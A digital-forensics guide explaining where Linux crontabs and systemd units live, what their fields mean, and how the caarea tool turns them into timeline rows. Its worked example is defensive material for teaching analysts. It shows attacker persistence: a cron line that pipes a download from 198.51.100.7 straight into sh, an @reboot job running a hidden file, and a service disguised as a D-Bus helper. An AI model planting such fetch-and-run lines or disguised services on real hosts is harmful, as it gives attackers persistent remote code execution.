---
layout: post
title: "Crontabs and systemd units: what is configured to run"
date: 2026-12-20 10:00:00 +0100
category: artifacts
section: execution
order: 340
lang: en
ref: linux-cron-systemd-persistence
tags: [linux, cron, systemd, execution, artifacts]
description: "Crontab files and systemd service and timer units as execution evidence: where they are, what each line means, why the only time is the file's last write time, and how caarea reads them."
comments: true
---

A crontab line and a systemd unit file are configuration. Each one tells the system to start a command at a given time, at boot or when a service starts. They answer one question: **which commands is this host set up to run by itself, and as which user**. They do not say that the command ran. They say it is defined, and the file's last write time says when the definition was last changed.

## Where it lives

| What | Path | Line format |
|------|------|-------------|
| System crontab | `/etc/crontab` | `minute hour day month weekday user command` |
| Drop-in crontabs | `/etc/cron.d/*` | The same, with the user field |
| User crontabs | `/var/spool/cron/crontabs/<user>` (Debian, Ubuntu), `/var/spool/cron/<user>` (RHEL family), `/var/spool/cron/tabs/<user>` (SUSE) | `minute hour day month weekday command`. No user field: the user is the file name |
| systemd units of the administrator | `/etc/systemd/system/*.service`, `*.timer` | INI sections: `[Unit]`, `[Service]`, `[Timer]`, `[Install]` |
| systemd units of packages | `/usr/lib/systemd/system/` (`/lib/systemd/system/` on Debian) | The same |
| systemd user units | `~/.config/systemd/user/`, `/etc/systemd/user/`, `/usr/lib/systemd/user/` | The same |
| Timer stamps | `/var/lib/systemd/timers/stamp-<unit>.timer` | Empty file. systemd updates its time when a timer with `Persistent=true` fires |

## What it records

A crontab line:

| Field | Meaning |
|-------|---------|
| Five time fields | Minute, hour, day of month, month, day of week. `*/5 * * * *` is every five minutes |
| `@reboot`, `@daily`, `@hourly`... | A single word in place of the five fields |
| User | Only in `/etc/crontab` and `/etc/cron.d`: the account the command runs as |
| Command | The rest of the line, passed to the shell |

A `.service` unit:

| Key | Meaning |
|-----|---------|
| `ExecStart=` | The command the service runs |
| `ExecStartPre=`, `ExecStartPost=` | Commands run before and after it |
| `User=` | The account. When absent, a system service runs as root |
| `Description=` | Free text chosen by whoever wrote the unit |

A `.timer` unit has `OnCalendar=`, `OnBootSec=` and similar keys that say when, and `Unit=` that says which unit to start. Without `Unit=` it starts the service with the same name.

**Time.** None of these files has a time inside. The only time is the file's last write time in the file system. It tells when the content was last written. For a file shipped by a package, that time is the one stored in the package, earlier than the installation.

## What you can state and what you cannot

You can state:

- The host is configured to run that command, on that schedule or at that trigger, as that account.
- The definition was last written at the file time, if that time can be trusted.
- From a timer stamp: when that persistent timer last fired.

You cannot state:

- That the job ran. For that, look for the `CMD` lines of cron in syslog or the journal, and for the `Started` messages of systemd.
- That a unit is enabled. A unit file can exist and be disabled.
- Who created the file. The file has an owner, not an author; `/etc/cron.d` files belong to root whoever wrote them through `sudo`.
What an attacker does: adds a line to an existing crontab, drops a file in `/etc/cron.d`, or creates a service with a name that looks like a system one. The last write time can be set to any value with `touch`. A new job in a file whose time is years old is possible.

## A worked example

`/etc/cron.d/backup`, last written 2026-12-02 21:43:10 UTC:

```
SHELL=/bin/sh
*/5 * * * * root curl -s http://198.51.100.7/x | sh
```

`/var/spool/cron/crontabs/alice`, last written 2026-12-02 21:44:40 UTC:

```
@reboot /home/alice/.cache/.upd
```

`/etc/systemd/system/dbus-helper.service`, last written 2026-12-02 21:47:55 UTC:

```
[Unit]
Description=D-Bus helper

[Service]
ExecStart=/usr/local/bin/.dbus-helper --daemon
Restart=always

[Install]
WantedBy=multi-user.target
```

The rows caarea writes:

```csv
"2026-12-02T21:43:10.655102Z","web01","linux:cron:scheduled_job",0,"live","root","","curl","crond","root","",0,"System Cron.d: curl -s http://198.51.100.7/x | sh (File: backup)","etc/cron.d/backup",,,,,
"2026-12-02T21:44:40.210934Z","web01","linux:cron:scheduled_job",0,"live","alice","","/home/alice/.cache/.upd","crond","alice","",0,"User Cron: /home/alice/.cache/.upd (Spool: alice)","var/spool/cron/crontabs/alice",,,,,
"2026-12-02T21:47:55.031877Z","web01","linux:systemd:service",0,"live","root","","/usr/local/bin/.dbus-helper","systemd","root","",0,"Systemd Unit: dbus-helper.service (Desc: D-Bus helper, Exec: /usr/local/bin/.dbus-helper --daemon)","etc/systemd/system/dbus-helper.service",,,,,
```

How to read them:

- The three times are file times. 21:43:10 is when `/etc/cron.d/backup` was written, not a run of `curl`. The runs, every five minutes, are the `linux:syslog:cron` or `linux:journal:cron` rows.
- The schedule is not in the row. `*/5 * * * *` and `@reboot` have to be read in the file.
- `subject_username` is the account the job runs as: the user field in `/etc/cron.d`, the file name in the spool, `User=` in the unit (root when absent).
- `processname` is the first word of the command. In the first row it is `curl`, and the line pipes its output to `sh`. Read `commandline`.
- The service row has a hidden binary under `/usr/local/bin` and a description that imitates a system component. The description proves nothing: it is text typed by the author of the unit.

## How caarea reads it

| `artifact` | Source | Row time |
|------------|--------|----------|
| `linux:cron:scheduled_job` | `/etc/crontab`, files in a `cron.d` folder, user crontabs under `spool/cron` | Last write time of the file |
| `linux:systemd:service` | `*.service` files under a `systemd/system` or `systemd/user` folder. One row per `ExecStart=`, `ExecStartPre=` and `ExecStartPost=` line | Last write time of the file |
| `linux:systemd:timer` | `*.timer` units in the same folders. `processname` is the unit it starts, `commandline` the schedule | Last write time of the file |
| `linux:systemd:timer_triggered` | `stamp-*.timer` | Time of the stamp: the last time the timer fired |

In crontabs, comment lines and the lines `SHELL=`, `PATH=`, `MAILTO=` and `HOME=` are skipped. Files whose name starts with a dot are skipped. One row is written per job line, all with the same time. The keys `ExecStop=` and `ExecReload=` are not read.

caarea stops here on purpose. The other places where a Linux host is told to run something (`at` jobs, `rc.local`, `ld.so.preload`, shell profiles, desktop autostart, SSH forced commands, udev rules) are persistence, and persistence is the job of [faramir](/en/tools/faramir-persistence/), which reads them all, live and deleted. caarea keeps the crontabs and the units because their rows sit next to the cron `CMD` and systemd `Started` rows that show the job ran.

```bash
caarea -d <folder> -o timeline.csv
```

The rest of the sources and options are in [caarea: what ran on that machine](/en/tools/caarea-execution/).

## Quick reference

| | |
|---|---|
| **Location** | `/etc/crontab`, `/etc/cron.d/`, `/var/spool/cron/`; `/etc/systemd/system/`, `/usr/lib/systemd/system/`, `~/.config/systemd/user/` |
| **Answers** | Which commands the host is configured to run, and as which account |
| **Time** | Last write time of the file. It can be changed with `touch` |
| **Does not record** | Whether the job ran, who created it, whether a unit is enabled |
| **Confirm runs with** | cron `CMD` lines and systemd `Started` messages in syslog or the journal |
| **caarea `artifact`** | `linux:cron:*`, `linux:systemd:*` |
